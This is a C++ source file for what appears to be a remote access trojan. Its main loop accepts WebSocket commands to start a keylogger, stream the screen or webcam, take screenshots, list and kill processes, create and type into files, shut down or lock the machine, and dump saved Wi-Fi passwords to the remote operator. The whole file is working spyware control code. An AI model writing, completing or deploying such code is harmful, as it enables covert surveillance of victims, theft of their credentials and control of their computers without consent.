#include "keylogger.hpp"
#include "power.hpp"
#include "process.hpp"
#include "stream.hpp"
#include "wifi_scanner.hpp"
#include "live_editor_update.hpp"
#include "system_info.hpp"

#include <boost/beast.hpp>
#include <boost/asio.hpp>
#include <boost/beast/websocket.hpp>
#include <iostream>

int main() {
    boost::asio::io_context io;
    boost::asio::ip::tcp::acceptor acceptor(io, 
        boost::asio::ip::tcp::endpoint(boost::asio::ip::tcp::v4(), 8080));

    boost::asio::ip::tcp::socket socket(io);
    
    acceptor.accept(socket);
    
    std::cout << "Client connected!" << std::endl;
    
    auto ws = std::make_shared<boost::beast::websocket::stream<boost::asio::ip::tcp::socket>>(std::move(socket));
    ws->accept();
    std::cout << "WebSocket handshake completed." << std::endl;
    
    std::shared_ptr<Stream> stream_ptr = std::make_shared<Stream>(ws);
    std::shared_ptr<KeyLogger> keylogger_ptr = std::make_shared<KeyLogger>(ws);
    std::shared_ptr<Process> process_ptr = std::make_shared<Process>(ws);
    std::shared_ptr<LiveEditor> live_editor = std::make_shared<LiveEditor>(ws);
    std::shared_ptr<SystemInfo> sys_info_ptr = std::make_shared<SystemInfo>(ws);
    
    while (true) {
        boost::beast::flat_buffer buffer;
        boost::system::error_code ec;

        ws->read(buffer, ec);

        if (ec == boost::beast::websocket::error::closed) break;
        
        std::string response = boost::beast::buffers_to_string(buffer.data());
        
        if (live_editor->is_editing()) {
            if (response.rfind("KEYDOWN", 0) == 0) {
                int vk = std::stoi(response.substr(8));
                live_editor->set_key_state(vk, true);
                
                live_editor->update_file(std::to_string(vk));

            } else if (response.rfind("KEYUP", 0) == 0) {
                int vk = std::stoi(response.substr(6));
                live_editor->set_key_state(vk, false);
            }
            continue;
        }

        if (response == "get system info") {
            sys_info_ptr->send_info();
        }
        
        if (response == "screenshot") {
            std::thread([stream_ptr]() {
                stream_ptr->screenshot();
            }).detach();
        }
        if (response == "screen start") {
            std::thread([stream_ptr]() {
                stream_ptr->stream_start(true);
            }).detach();
        }
        else if (response == "webcam start") {
            std::thread([stream_ptr]() {
                stream_ptr->stream_start(false);
            }).detach();
        }
        else if (response == "screen stop" || response == "webcam stop") {
            if (stream_ptr) {
                stream_ptr->stream_stop();
            }
        }
        else if (response == "keylog start") {
            std::thread([keylogger_ptr]() {
                keylogger_ptr->run();
            }).detach();
        }
        else if (response == "keylog stop") {
            if (keylogger_ptr) {
                keylogger_ptr->stop();
            }
        }
        else if (response == "shutdown") {
            Power power(ws);
            power.shutdown();
        }
        else if (response == "restart") {
            Power power(ws);
            power.restart();
        }
        else if (response == "lock") {
            Power power(ws);
            power.lock_screen();
        }
        else if (response == "list process") {
            process_ptr->list_processes();
        }
        else if (response == "list app") {
            process_ptr->list_applications();
        }
        else if (response.rfind("start ", 0) == 0) {
            std::string name = response.substr(6);
            process_ptr->start(name);
        }
        else if (response.rfind("stop ", 0) == 0) {
            std::string name = response.substr(5);
            process_ptr->stop(name);
        }
        else if (response == "list all wifi") {
            std::vector<std::string> profiles = get_wifi_profiles();
            std::string output;
            for (const auto& profile : profiles) {
                output += profile + ": "+ get_wifi_password(profile) + "\n";
                ws->binary(false);
                ws->write(boost::asio::buffer(output));
            }
        }
        else if (response.rfind("get wifi ", 0) == 0) {
            std::string profile = response.substr(9);
            std::string output = profile + ": " + get_wifi_password(profile) + "\n";
            
            ws->binary(false);
            ws->write(boost::asio::buffer(output));
        }
        else if (response.rfind("create file", 0) == 0) {
            std::string filename = response.substr(12);
            process_ptr->create_file(filename);
        }
        else if (response.rfind("write file", 0) == 0) {
            std::string filename = response.substr(11);
            process_ptr->create_file(filename);
            live_editor->set_filename(filename);
            live_editor->set_editing(true);
        }
        if (response.size()) std::cout << response << '\n';
    }
    
    // Clean up and close
    ws->close(boost::beast::websocket::close_code::normal);
    stream_ptr = nullptr;
    keylogger_ptr = nullptr;
    process_ptr = nullptr;
    live_editor = nullptr;
}

